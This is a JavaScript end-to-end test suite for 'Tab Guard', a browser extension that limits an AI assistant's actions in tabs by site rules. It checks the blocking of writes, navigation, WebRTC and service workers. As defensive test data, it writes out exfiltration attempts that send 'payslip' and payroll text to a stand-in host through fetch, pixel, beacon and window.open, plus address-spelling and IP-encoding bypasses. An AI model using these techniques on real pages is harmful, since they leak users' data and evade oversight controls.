// node tests/browser/tab_guard/run.mjs [part ...]
//
// Tab Guard end to end, in a real Chromium: the extension, botrbac's native messaging
// host, a role as the website would send it, a stand-in assistant that drives a tab
// through the debugger, and the audit rows that would go to Activity. Not part of
// scripts/check: it needs a browser (Playwright's Chromium, or CHROMIUM=/path/to/chrome).
//
// The parts (PARTS below) stand alone: with no name they all run here, one after another in
// one browser; all.mjs, which CI uses, gives each a browser of its own and runs them at once.
// Nearly all the time is waiting for the guard's next look, so that costs little.
import assert from "node:assert/strict";
import { createSocket } from "node:dgram";
import { rmSync } from "node:fs";
import path from "node:path";
import { botrbacHome, freePort, launch, sleep } from "./browser.mjs";
import { PART_NAMES } from "./parts.mjs";
import { serve } from "./site.mjs";

const PORT = await freePort();
const MAIL = `http://mail.test:${PORT}/`;
const OTHER = `http://other.test:${PORT}/`;
const SW = `http://sw.test:${PORT}/`; // a site with a service worker (needs a secure origin)
const SETTLE = 1200; // longer than the guard's poll

const { server, posts, hits, sockets } = await serve(PORT);
// Stands in for a STUN/TURN server: counts what any page's WebRTC sends to it.
const turn = createSocket("udp4");
let packets = 0;
turn.on("message", () => packets++);
await new Promise((ok) => turn.bind(0, "127.0.0.1", ok));
const botrbac = botrbacHome();
botrbac.role(["*"]);
const { guard, agent, close, stopGuard, openTab, profile } = await launch({
  link: botrbac.link,
  flags: [`--unsafely-treat-insecure-origin-as-secure=http://sw.test:${PORT}`],
});
const A = (name, ...args) => agent.call((n, a) => self.agent[n](...a), name, args);
// `guarded`, `rules`, `status` and `refresh` are the worker's own.
const taken = () => guard.call(() => [...guarded.keys()]);
const local = async () => (await guard.call(async () => (await chrome.storage.local.get("log")).log || [])).map((r) => r.kind);
const hasBar = (tab) =>
  agent.call(async (id) => (await chrome.scripting.executeScript({ target: { tabId: id }, func: () => Boolean(document.querySelector("[data-botrbac-bar]")) }))[0].result, tab);
// The role changes on the website; the extension hears of it at its next check.
async function role(patterns) {
  botrbac.role(patterns);
  await guard.call(() => refresh());
}
// What a page does when the assistant clicks something on it: script with a user gesture,
// so the browser lets it open tabs and windows.
const gesture = (tab, expression) =>
  agent.call(
    async (id, e) => (await chrome.debugger.sendCommand({ tabId: id }, "Runtime.evaluate", { expression: e, awaitPromise: true, returnByValue: true, userGesture: true })).result.value,
    tab,
    expression,
  );
// The same for a function, with its arguments passed as values (Runtime.callFunctionOn), so
// no value is spliced into script text.
const gestureWith = (tab, func, ...args) =>
  agent.call(
    async (id, f, a) => {
      const target = { tabId: id };
      const page = await chrome.debugger.sendCommand(target, "Runtime.evaluate", { expression: "globalThis" });
      const out = await chrome.debugger.sendCommand(target, "Runtime.callFunctionOn", { objectId: page.result.objectId, functionDeclaration: f, arguments: a.map((value) => ({ value })), awaitPromise: true, returnByValue: true, userGesture: true });
      if (out.exceptionDetails) throw new Error(out.exceptionDetails.exception?.description || out.exceptionDetails.text);
      return out.result.value;
    },
    tab,
    String(func),
    args,
  );
const tabs = () => agent.call(async () => (await chrome.tabs.query({})).map((t) => t.id));
const read = (tab, func) => agent.call(async (id, f) => (await chrome.scripting.executeScript({ target: { tabId: id }, func: new Function(`return (${f})()`) }))[0].result, tab, String(func));
const held = () => guard.call(() => [...guarded].filter(([, e]) => !e.pending).map(([id, e]) => ({ id, opener: e.opener })));
const post = (tab) => A("run", tab, "fetch('/send',{method:'POST'}).then(r=>r.text()).catch(()=>'blocked')");
const closeOthers = async (keep) => {
  for (const id of await tabs()) if (!keep.has(id)) await agent.call((i) => chrome.tabs.remove(i), id);
};
// A tab on the mail site that the assistant is about to use.
async function openMail() {
  const tab = await A("open", MAIL);
  await sleep(SETTLE);
  return tab;
}
let failed = 0;
async function step(name, fn) {
  try {
    await fn();
    console.log("ok   ", name);
  } catch (error) {
    failed++;
    console.log("FAIL ", name, "\n      ", String(error.message).split("\n").slice(0, 9).join(" "));
  }
}

// The extension's first answer from botrbac: a second or so, longer while other browsers start.
for (let tries = 0; tries < 80 && !(await guard.call(() => status.at)); tries++) await sleep(250);
if (!(await guard.call(() => status.at))) console.log("note: the extension had no answer from botrbac in 20 seconds");

// Each part sets the role it needs and opens its own tabs; what it leaves open is closed.
const PARTS = {};

PARTS.rules = async () => {
  const tab = await openMail();

  await step("the extension is linked to this computer's role", async () => {
    const status = await guard.call(() => status);
    assert.equal(status.linked, true, status.error);
    assert.equal(status.role, "Browser test");
  });

  await step("Chrome takes every pattern the rules use", async () => {
    const refused = await guard.call(async () => {
      const rules = { only: null, off: ["a.test"], off_all: false, read: ["b.test"], read_all: false };
      const out = [];
      for (const { rule } of TabGuardRules.tabRules(rules, 1, 1)) {
        const regex = rule.condition.regexFilter;
        if (regex && !(await chrome.declarativeNetRequest.isRegexSupported({ regex })).isSupported) out.push(regex);
      }
      return out;
    });
    assert.deepEqual(refused, []);
  });

  // ---- a role with no website rules: everything is accepted ------------------------
  await A("attach", tab);
  await sleep(SETTLE);
  await step("no rules: the assistant's tab is noticed and nothing is limited", async () => {
    assert.deepEqual(await taken(), [tab]);
    assert.equal(await hasBar(tab), false);
    assert.equal(await post(tab), "delivered");
    await A("click", tab, "#send");
    await sleep(500);
    assert.match(await A("run", tab, "document.querySelector('#result').textContent"), /^Sent/);
    assert.equal(await A("goto", tab, OTHER), "ok");
    await sleep(600);
    assert.equal(await A("run", tab, "location.hostname"), "other.test");
    assert.equal(botrbac.rows().length, 0);
  });
  posts.length = 0;
  await A("goto", tab, MAIL);
  await sleep(SETTLE);

  // ---- the person adds a rule while the assistant is working -------------------------
  await role(["*", "site-read/mail.test"]);
  await sleep(600);
  await step("look only, added mid-session: holds without the assistant starting again", async () => {
    assert.equal(await hasBar(tab), true);
    assert.equal(await post(tab), "blocked");
  });
  await step("look only: a click on Send sends nothing", async () => {
    await A("click", tab, "#send");
    await sleep(600);
    assert.match(await A("run", tab, "document.querySelector('#result').textContent"), /^Not sent/);
  });
  await step("look only: a form that posts by leaving the page is stopped too", async () => {
    await A("run", tab, "document.querySelector('#plain').submit()");
    await sleep(700);
    assert.deepEqual(posts, []);
  });
  await step("look only is per site: another site still works", async () => {
    await A("goto", tab, MAIL);
    await sleep(SETTLE);
    assert.equal(await A("goto", tab, OTHER), "ok");
    await sleep(SETTLE);
    assert.equal(await hasBar(tab), false);
    assert.equal(await post(tab), "delivered");
    assert.deepEqual(posts, [`other.test:${PORT}/send`]);
    // ...but not as a way to write to the look-only site from there.
    const cross = await A("run", tab, `fetch('${MAIL}send',{method:'POST',mode:'no-cors'}).then(()=>'went').catch(()=>'blocked')`);
    assert.equal(cross, "blocked");
  });
  posts.length = 0;
  await A("goto", tab, MAIL);
  await sleep(SETTLE);
  await A("detach", tab);
  await sleep(SETTLE);
  await step("when the assistant leaves, the person can send again", async () => {
    assert.deepEqual(await taken(), []);
    assert.equal(await hasBar(tab), false);
    await agent.call((id) => chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => sendReply() }), tab);
    await sleep(500);
    assert.deepEqual(posts, [`mail.test:${PORT}/send`]);
  });

  // ---- sites assistants are kept off ------------------------------------------------
  await role(["*", "site-off/other.test"]);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("a site that is off: the assistant cannot open it", async () => {
    assert.equal(await A("goto", tab, OTHER), "net::ERR_BLOCKED_BY_CLIENT");
  });
  // The extension then moves the tab to its own page, where the assistant has no hold on it.
  // Wait for that: a visit started meanwhile could be replaced by it.
  await sleep(SETTLE);
  await step("...and the tab is moved away", async () => {
    assert.match(await A("url", tab), /^chrome-extension:\/\/.*blocked\.html/);
  });
  await A("detach", tab).catch(() => {}); // Chrome may have let go already
  await agent.call((id, url) => chrome.tabs.update(id, { url }), tab, MAIL);
  await sleep(SETTLE);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("a site that is off: no request reaches it from the assistant's tab", async () => {
    const out = await A("run", tab, `fetch('${OTHER}?q=1',{mode:'no-cors'}).then(()=>'went').catch(()=>'blocked')`);
    assert.equal(out, "blocked");
    assert.equal(await post(tab), "delivered"); // the site it is on is not limited
  });
  const away = await A("open", OTHER);
  await sleep(SETTLE);
  await A("attach", away);
  await sleep(SETTLE);
  await step("a tab taken while on a site that is off is moved away", async () => {
    assert.match(await A("url", away), /^chrome-extension:\/\/.*blocked\.html/);
  });
  await step("...and the assistant has lost its hold on that tab", async () => {
    await assert.rejects(A("text", away));
  });
  await A("detach", tab);
  await sleep(SETTLE);

  // ---- only these sites ---------------------------------------------------------------
  await role(["*", "site/mail.test"]);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("only these sites: a page on the list cannot send what it shows to another site", async () => {
    hits.length = 0;
    const other = JSON.stringify(OTHER);
    const tried = await A(
      "run",
      tab,
      `(async () => {
        const out = [];
        out.push(await fetch(${other} + "collect?secret=payslip", { mode: "no-cors" }).then(() => "sent", () => "blocked"));
        out.push(await fetch(${other} + "steal", { method: "POST", mode: "no-cors", body: "x" }).then(() => "sent", () => "blocked"));
        out.push(await new Promise((ok) => { const i = new Image(); i.onload = () => ok("sent"); i.onerror = () => ok("blocked"); i.src = ${other} + "pixel?secret=payslip"; }));
        navigator.sendBeacon(${other} + "beacon", "payslip");
        out.push(await fetch("/").then((r) => (r.ok ? "own site ok" : "own site failed"), () => "own site blocked"));
        return out.join(", ");
      })()`,
    );
    await sleep(500);
    assert.equal(tried, "blocked, blocked, blocked, own site ok");
    assert.deepEqual(hits.filter((h) => h.includes("other.test")), [], "something reached the other site");
  });
  await step("only these sites: the tab cannot be taken anywhere else", async () => {
    assert.equal(await A("goto", tab, OTHER), "net::ERR_BLOCKED_BY_CLIENT");
  });
  await A("detach", tab);
  await sleep(SETTLE);

  // ---- what reaches Activity ---------------------------------------------------------
  await step("the rows for Activity name the rule that fired and no address", async () => {
    const rows = botrbac.rows();
    const said = new Set(rows.map((r) => `${r.tool} ${r.decision} ${r.reason}`));
    for (const want of [
      "tab-guard/write deny site-read mail.test",
      "tab-guard/open deny site-off other.test",
      "tab-guard/open deny not on the role's site list",
    ]) {
      assert.ok(said.has(want), `no row: ${want}\n${[...said].join("\n")}`);
    }
    for (const row of rows) {
      assert.equal(row.role, "Browser test");
      assert.equal(row.via, "tab-guard");
      assert.doesNotMatch(JSON.stringify(row), new RegExp(`${PORT}|http|send`));
    }
    assert.ok(rows.length <= 8, `${rows.length} rows: the same rule is reported once a minute`);
  });
  await step("the popup's own list has the rest, and stays in the browser", async () => {
    const seen = new Set(await local());
    for (const kind of ["taken", "released", "blocked-write", "blocked-site", "outside"]) {
      assert.ok(seen.has(kind), `no ${kind} line`);
    }
  });

};

// ---- tabs a page in the assistant's tab opens ----------------------------------------
PARTS["new-tabs"] = async () => {
  await role(["*", "site-read/mail.test"]);
  const tab = await openMail();
  await A("attach", tab);
  await sleep(SETTLE);
  const before = new Set(await tabs());
  await step("look only: a tab the page opens is held too, and cannot be used to send", async () => {
    posts.length = 0;
    // Same site, so the page can run code in the new tab (window.open hands it over).
    const out = await gesture(
      tab,
      "new Promise((ok) => { const w = window.open('/'); w.addEventListener('load', () => w.fetch('/send', { method: 'POST', body: 'x' }).then((r) => r.text()).then(ok, () => ok('blocked'))); })",
    );
    assert.equal(out, "blocked");
    // ...and right away, while the new tab is still empty.
    const early = await gesture(tab, "window.open('/').fetch('/send', { method: 'POST', body: 'x' }).then((r) => r.text(), () => 'blocked')");
    assert.equal(early, "blocked");
    for (const how of [
      "window.open('/', '_blank', 'noopener')",
      "window.open('/', 'w', 'popup,width=400,height=400')",
      "(() => { const f = document.createElement('form'); f.method = 'post'; f.action = '/send'; f.target = '_blank'; document.body.append(f); f.submit(); })()",
    ]) await gesture(tab, `void ${how}`);
    await sleep(SETTLE);
    assert.deepEqual(posts, []);
  });
  let child;
  await step("...it carries the look-only bar, and the popup says where it came from", async () => {
    const opened = (await held()).filter((h) => h.opener === tab);
    assert.ok(opened.length >= 4, JSON.stringify(opened));
    child = opened[0].id;
    assert.equal(await hasBar(child), true);
  });
  await A("detach", tab);
  await sleep(SETTLE);
  await step("...and is let go with the assistant's tab", async () => {
    assert.deepEqual(await held(), []);
    posts.length = 0;
    await agent.call((id) => chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => sendReply() }), child);
    await sleep(500);
    assert.deepEqual(posts, [`mail.test:${PORT}/send`]);
  });
  await closeOthers(before);
  await step("look only: a tab the page opened just before the assistant's tab was noticed is held too", async () => {
    // Opened in the same moment the assistant takes the tab, before the guard's next look.
    await A("attach", tab);
    await gesture(tab, "void window.open('/')");
    await sleep(SETTLE);
    const opened = (await held()).filter((h) => h.opener === tab);
    assert.equal(opened.length, 1, JSON.stringify(await held()));
    posts.length = 0;
    await agent.call((id) => chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => sendReply() }), opened[0].id);
    await sleep(500);
    assert.deepEqual(posts, []);
  });
  await A("detach", tab);
  await sleep(SETTLE);
  await closeOthers(before);

  await role(["*", "site/mail.test"]);
  await A("attach", tab);
  await sleep(SETTLE);
  await step("only these sites: a new tab cannot carry the page to another site", async () => {
    hits.length = 0;
    await gestureWith(tab, (to) => void window.open(to + "leak?d=" + encodeURIComponent(document.querySelector("#payroll").innerText)), OTHER);
    await gestureWith(tab, (to) => void window.open(to + "leak2?d=" + encodeURIComponent(document.querySelector("#payroll").innerText), "_blank", "noopener"), OTHER);
    await gestureWith(tab, (to) => void window.open(to + "leak3?d=" + encodeURIComponent(document.querySelector("#payroll").innerText), "p", "popup"), OTHER);
    await gestureWith(tab, (to) => {
      const a = document.createElement("a");
      a.href = to + "leak4?d=" + encodeURIComponent(document.querySelector("#payroll").innerText);
      a.target = "_blank";
      document.body.append(a);
      a.click();
    }, OTHER);
    await sleep(SETTLE);
    assert.deepEqual(hits.filter((h) => h.includes("other.test")), [], "something reached the other site");
  });
  await closeOthers(before);
  await step("only these sites: a tab the person opens meanwhile is not held", async () => {
    // As from a bookmark or the address bar: no page asked for it. Chrome holds every new
    // tab until it is known who opened it, and loads it again once it is.
    const known = new Set(await tabs());
    await openTab(OTHER + "mine");
    await sleep(SETTLE);
    const [mine, ...more] = (await tabs()).filter((id) => !known.has(id));
    assert.deepEqual(more, []);
    assert.equal(await read(mine, () => location.href), OTHER + "mine");
    assert.equal(await read(mine, () => document.title), "Inbox · Example Mail");
    assert.deepEqual((await held()).map((h) => h.id), [tab]);
  });
  await step("only these sites: a tab an extension opens for the person is not held either", async () => {
    // A password manager's "open and fill", say. From Chrome 161 its page names the extension
    // as what asked for it, so Tab Guard waits its full second and a half before letting it go.
    const mine = await A("open", OTHER + "theirs");
    await sleep(1500 + SETTLE);
    assert.equal(await read(mine, () => location.href), OTHER + "theirs");
    assert.equal(await read(mine, () => document.title), "Inbox · Example Mail");
    assert.deepEqual(await taken(), [tab]);
  });
  await A("detach", tab);
  await sleep(SETTLE);
  await closeOthers(before);
};

// ---- a site's own service worker -----------------------------------------------------
PARTS["service-worker"] = async () => {
  await role(["*", "site-read/sw.test"]);
  const site = await A("open", SW + "with-worker");
  await sleep(SETTLE);
  await A("attach", site);
  await sleep(SETTLE);
  await A("goto", site, SW); // now the worker has the page
  await sleep(SETTLE);
  await step("look only: a POST the site's service worker sends on is blocked", async () => {
    assert.equal(await A("run", site, "Boolean(navigator.serviceWorker.controller)"), true);
    posts.length = 0;
    assert.equal(await post(site), "blocked");
    await sleep(300);
    assert.deepEqual(posts, []);
  });
  await role(["*", "site/sw.test"]);
  await sleep(600);
  await step("only these sites: the site's service worker cannot send to another site", async () => {
    hits.length = 0;
    assert.equal(await A("run", site, `fetch('/relay?to=' + encodeURIComponent(${JSON.stringify(OTHER)} + 'w')).then((r) => r.text())`), "blocked");
    await sleep(300);
    assert.deepEqual(hits.filter((h) => h.includes("other.test")), []);
  });
  await A("detach", site);
  await sleep(SETTLE);
  await step("...and when the assistant leaves, the worker works for the person again", async () => {
    posts.length = 0;
    const sent = await agent.call(
      async (id) => (await chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => fetch("/send", { method: "POST" }).then((r) => r.text(), () => "blocked") }))[0].result,
      site,
    );
    assert.equal(sent, "delivered");
    assert.deepEqual(posts, [`sw.test:${PORT}/send`]);
    assert.equal(await guard.call(async () => (await chrome.declarativeNetRequest.getSessionRules()).length), 0);
  });

};

// ---- ways around a rule for a site ----------------------------------------------------
PARTS["ways-around"] = async () => {
  await role(["*", "site-read/mail.test"]);
  const tab2 = await openMail();
  await A("attach", tab2);
  await sleep(SETTLE);
  const socket = (to) =>
    A("run", tab2, `new Promise((ok) => { const s = new WebSocket(${JSON.stringify(to).replace(/</g, "\\u003c")}); s.onopen = () => ok("open"); s.onerror = () => ok("blocked"); })`);
  await step("look only: the page cannot open a WebSocket, to its own site or another", async () => {
    sockets.length = 0;
    assert.equal(await socket(MAIL.replace("http", "ws")), "blocked");
    assert.equal(await socket(OTHER.replace("http", "ws")), "blocked");
    assert.deepEqual(sockets, []);
  });
  await step("look only: a link that says it changes something is refused, a search for the word is not", async () => {
    hits.length = 0;
    assert.equal(await A("goto", tab2, MAIL + "unsubscribe?u=7"), "net::ERR_BLOCKED_BY_CLIENT");
    await A("goto", tab2, MAIL + "search?q=unsubscribe");
    await sleep(400);
    const image = await A("run", tab2, `new Promise((ok) => { const i = new Image(); i.onload = i.onerror = () => ok("done"); i.src = "/x?action=delete&id=1"; })`);
    assert.equal(image, "done");
    assert.deepEqual(hits.filter((h) => /unsubscribe|delete/.test(h)), [`GET mail.test:${PORT}/search?q=unsubscribe`]);
  });
  await role(["*", "site-off/other.test"]);
  await sleep(600);
  await step("a site that is off: another spelling of its address does not reach it", async () => {
    hits.length = 0;
    // A refused page can be moved to the blocked page, which ends the assistant's hold: go
    // back and take the tab again, so that each address is tried from a held tab.
    const again = async () => {
      await sleep(400);
      if (!(await A("url", tab2)).includes("blocked.html")) return;
      await agent.call((id, url) => chrome.tabs.update(id, { url }), tab2, MAIL);
      await sleep(SETTLE);
      await A("attach", tab2);
      await sleep(400);
      assert.ok((await taken()).includes(tab2));
    };
    await A("goto", tab2, MAIL);
    for (const url of [`http://other.test.:${PORT}/`, `http://OTHER.test:${PORT}/`, `http://www.other.test:${PORT}/`, `http://x@other.test:${PORT}/`]) {
      assert.equal(await A("goto", tab2, url), "net::ERR_BLOCKED_BY_CLIENT", url);
      await again();
    }
    // A number on the internet could be any site; one on this computer is not.
    for (const url of ["http://93.184.216.34/", "http://1572395042/", "http://0x5d.0xb8d822/", "http://[2606:2800:220:1::1]/"]) {
      assert.equal(await A("goto", tab2, url), "net::ERR_BLOCKED_BY_CLIENT", url);
      await again();
    }
    assert.equal(await A("goto", tab2, `http://127.0.0.1:${PORT}/`), "ok");
    assert.deepEqual(hits.filter((h) => h.includes("other.test")), []);
    await A("goto", tab2, MAIL);
  });
  const dotted = await A("open", `http://other.test.:${PORT}/`);
  await sleep(SETTLE);
  await A("attach", dotted);
  await sleep(SETTLE);
  await step("...and a tab taken there is moved away too", async () => {
    assert.match(await A("url", dotted), /blocked\.html/);
  });
  await A("detach", tab2);
  await sleep(SETTLE);
};

// ---- WebRTC, which Chrome's request rules never see --------------------------------------
PARTS.webrtc = async () => {
  // The page tries to reach a STUN server from its own world, a new empty frame, and a new
  // window: "sent" where WebRTC was there to use.
  const call = `(async () => {
    const wins = [self];
    for (const make of [(f) => f, (f) => { f.srcdoc = "x"; return f; }]) {
      const f = make(document.createElement("iframe"));
      const loaded = f.srcdoc && new Promise((ok) => { f.onload = ok; });
      document.body.append(f);
      await loaded;
      wins.push(f.contentWindow);
    }
    return Promise.all(wins.map(async (w) => {
      if (!w.RTCPeerConnection || !w.webkitRTCPeerConnection) return "gone";
      const c = new w.RTCPeerConnection({ iceServers: [{ urls: "stun:127.0.0.1:${turn.address().port}" }] });
      c.createDataChannel("x");
      await c.setLocalDescription(await c.createOffer());
      await new Promise((ok) => setTimeout(ok, 500));
      c.close();  // or it keeps retrying into the next step, where nothing may arrive
      return "sent";
    })).then((out) => out.join());
  })()`;
  const callFrom = (id) =>
    agent.call(async (tabId, code) => (await chrome.scripting.executeScript({ target: { tabId }, world: "MAIN", func: (c) => (0, eval)(c), args: [code] }))[0].result, id, call);
  await role(["*", "site-off/other.test"]);
  const caller = await openMail();
  await A("attach", caller);
  await sleep(SETTLE);
  await step("WebRTC works in a held tab that is neither look-only nor held to a list", async () => {
    packets = 0;
    assert.equal(await A("run", caller, call), "sent,sent,sent");
    assert.ok(packets > 0, "the test's own server saw nothing");
  });
  for (const [name, patterns] of [["look only", ["*", "site-read/mail.test"]], ["only these sites", ["*", "site/mail.test"]]]) {
    await role(patterns);
    await sleep(600);
    await step(`${name}: WebRTC is taken from the page that is open, and from its new frames`, async () => {
      packets = 0;
      assert.equal(await A("run", caller, call), "gone,gone,gone");
      assert.equal(packets, 0);
    });
    await step(`${name}: ...and from each next page, before its first script`, async () => {
      for (let i = 0; i < 10; i++) {
        await A("goto", caller, MAIL + "early?" + i);
        await sleep(100);
        assert.equal(await A("run", caller, "self.early"), "undefined undefined", `load ${i}`);
      }
      packets = 0;
      assert.equal(await A("run", caller, call), "gone,gone,gone");
      assert.equal(packets, 0);
    });
    await step(`${name}: the person's own tab of the same site keeps WebRTC meanwhile`, async () => {
      const mine = await A("open", MAIL + "early");
      await sleep(SETTLE);
      assert.equal(await callFrom(mine), "sent,sent,sent");
      await agent.call((id) => chrome.tabs.remove(id), mine);
    });
  }
  // A frame whose address has not loaded has RTCPeerConnection, out of webrtc.js's reach, and
  // so has a script in a world of its own. Chrome itself stops what they send.
  const stun = `{ iceServers: [{ urls: "stun:127.0.0.1:${turn.address().port}" }] }`;
  const callWith = (rtc) => `(async () => {
    const Rtc = ${rtc};
    if (!Rtc) return "gone";
    try {
      const c = new Rtc(${stun});
      c.createDataChannel("x");
      await c.setLocalDescription(await c.createOffer());
      await new Promise((ok) => setTimeout(ok, 500));
      c.close();
    } catch (error) { return error.name; }
    return "tried";
  })()`;
  const chromeVersion = await guard.call(() => CHROME);
  assert.ok(chromeVersion > 0, "the extension knows Chrome's version");
  const borrowed = callWith(`(() => { const f = document.createElement("iframe"); f.src = "/slow"; document.body.append(f); return f.contentWindow.RTCPeerConnection; })()`);
  const apart = (id) =>
    agent.call(
      async (tabId, expression) => {
        const target = { tabId };
        const { frameTree } = await chrome.debugger.sendCommand(target, "Page.getFrameTree");
        const { executionContextId: contextId } = await chrome.debugger.sendCommand(target, "Page.createIsolatedWorld", { frameId: frameTree.frame.id });
        return (await chrome.debugger.sendCommand(target, "Runtime.evaluate", { contextId, expression, awaitPromise: true, returnByValue: true })).result.value;
      },
      id,
      callWith("self.RTCPeerConnection"),
    );
  for (const [name, patterns] of [["look only", ["*", "site-read/mail.test"]], ["only these sites", ["*", "site/mail.test"]]]) {
    await role(patterns);
    await sleep(600);
    await A("goto", caller, MAIL + "held");
    await sleep(300);
    if (chromeVersion < 157) {
      // No header there, so this gets through (docs/tab-guard.md). The tab must live, though.
      await step(`${name}: known gap before Chrome 157: borrowed WebRTC works, and the tab does not crash`, async () => {
        assert.equal(await A("run", caller, borrowed), "tried");
        assert.equal(await A("run", caller, "1 + 1"), 2);
      });
      continue;
    }
    await step(`${name}: WebRTC borrowed from a frame that has not loaded sends nothing`, async () => {
      packets = 0;
      assert.equal(await A("run", caller, borrowed), "tried");
      assert.equal(packets, 0);
    });
    await step(`${name}: ...nor does the assistant's own script, in a world apart from the page's`, async () => {
      packets = 0;
      assert.equal(await apart(caller), "tried");
      assert.equal(packets, 0);
    });
  }
  await role(["*", "site-off/other.test"]);
  await sleep(600);
  await A("goto", caller, MAIL + "free");
  await sleep(300);
  await step("...and both do send in a held tab with neither rule, so the test can tell", async () => {
    packets = 0;
    assert.equal(await A("run", caller, borrowed), "tried");
    assert.ok(packets > 0, "borrowed");
    packets = 0;
    assert.equal(await apart(caller), "tried");
    assert.ok(packets > 0, "apart");
  });
  await role(["*", "site-read/mail.test"]);
  await sleep(600);
  await A("goto", caller, MAIL + "loads");
  await sleep(300);
  await step("look only: the page still loads from other sites, and through a redirect", async () => {
    const got = (url) => A("run", caller, `fetch(${JSON.stringify(url)}, { mode: "no-cors" }).then(() => "loaded", String)`);
    assert.equal(await got(OTHER), "loaded");
    assert.equal(await got(MAIL + "away?" + encodeURIComponent(OTHER)), "loaded");
    await A("goto", caller, MAIL + "away?" + encodeURIComponent(OTHER + "there"));
    await sleep(300);
    assert.equal(await A("url", caller), OTHER + "there");
    await A("goto", caller, MAIL);
  });
  await A("detach", caller);
  await sleep(SETTLE);
  await step("when the assistant leaves, a reload brings WebRTC back", async () => {
    await agent.call((id) => chrome.tabs.reload(id), caller);
    await sleep(SETTLE);
    assert.equal(await callFrom(caller), "sent,sent,sent");
    assert.deepEqual(await guard.call(() => chrome.scripting.getRegisteredContentScripts()), []);
  });

};

// ---- taking a tab ------------------------------------------------------------------------
PARTS.taking = async () => {
  await role(["*", "site-read/mail.test"]);
  const caller = await openMail();
  await A("attach", caller);
  await sleep(SETTLE);
  await step("an assistant that lets go and takes the tab again at once is held throughout", async () => {
    posts.length = 0;
    const out = [];
    for (let i = 0; i < 10; i++) {
      await A("detach", caller);
      await sleep(60);
      await A("attach", caller);
      out.push(await post(caller));
    }
    assert.equal([...new Set(out)].join(), "blocked");
    assert.deepEqual(posts, []);
  });
  await A("detach", caller);
  await sleep(SETTLE);
};

// ---- when something stops working: last, as it takes the link away ------------------------
PARTS.breaks = async () => {
  await role(["*", "site-read/mail.test"]);
  const tab2 = await openMail();
  await A("attach", tab2);
  await sleep(SETTLE);
  await step("a break in the link to botrbac leaves the last rules in force", async () => {
    rmSync(path.join(profile, "NativeMessagingHosts"), { recursive: true });
    await guard.call(() => refresh());
    assert.equal(await guard.call(() => status.linked), false);
    assert.equal(await guard.call(() => chrome.action.getBadgeText({})), "!");
    assert.equal(await post(tab2), "blocked");
  });
  await step("a restart of the extension's worker lets nothing through", async () => {
    posts.length = 0;
    // The page keeps trying to send while the worker goes away and comes back.
    await A("run", tab2, "void (self.sender = setInterval(() => fetch('/send', { method: 'POST' }).catch(() => {}), 5))");
    await stopGuard();
    await sleep(500);
    assert.deepEqual(posts, [], "while it was stopped");
    // Anything that wakes it: here, a new tab.
    await A("open", MAIL + "wake");
    await sleep(3000);
    assert.deepEqual(posts, [], "after it came back");
    assert.equal(await post(tab2), "blocked");
    await A("run", tab2, "clearInterval(self.sender)");
  });
  await A("detach", tab2);
  await sleep(SETTLE);
  await step("...and the restarted worker lets the tab go when the assistant does", async () => {
    posts.length = 0;
    await agent.call((id) => chrome.scripting.executeScript({ target: { tabId: id }, world: "MAIN", func: () => sendReply() }), tab2);
    await sleep(500);
    assert.deepEqual(posts, [`mail.test:${PORT}/send`]);
  });
};

try {
  assert.deepEqual(Object.keys(PARTS), PART_NAMES, "parts.mjs lists the parts");
  const wanted = process.argv.slice(2);
  for (const name of wanted) assert.ok(PARTS[name], `no part ${name}: ${PART_NAMES.join(", ")}`);
  const first = new Set(await tabs());
  for (const name of wanted.length ? wanted : PART_NAMES) {
    await PARTS[name]();
    await closeOthers(first);
  }
} finally {
  close();
  server.close();
  turn.close();
  botrbac.remove();
}
console.log(failed ? `\n${failed} failed` : "\nall passed");
process.exit(failed ? 1 : 0);
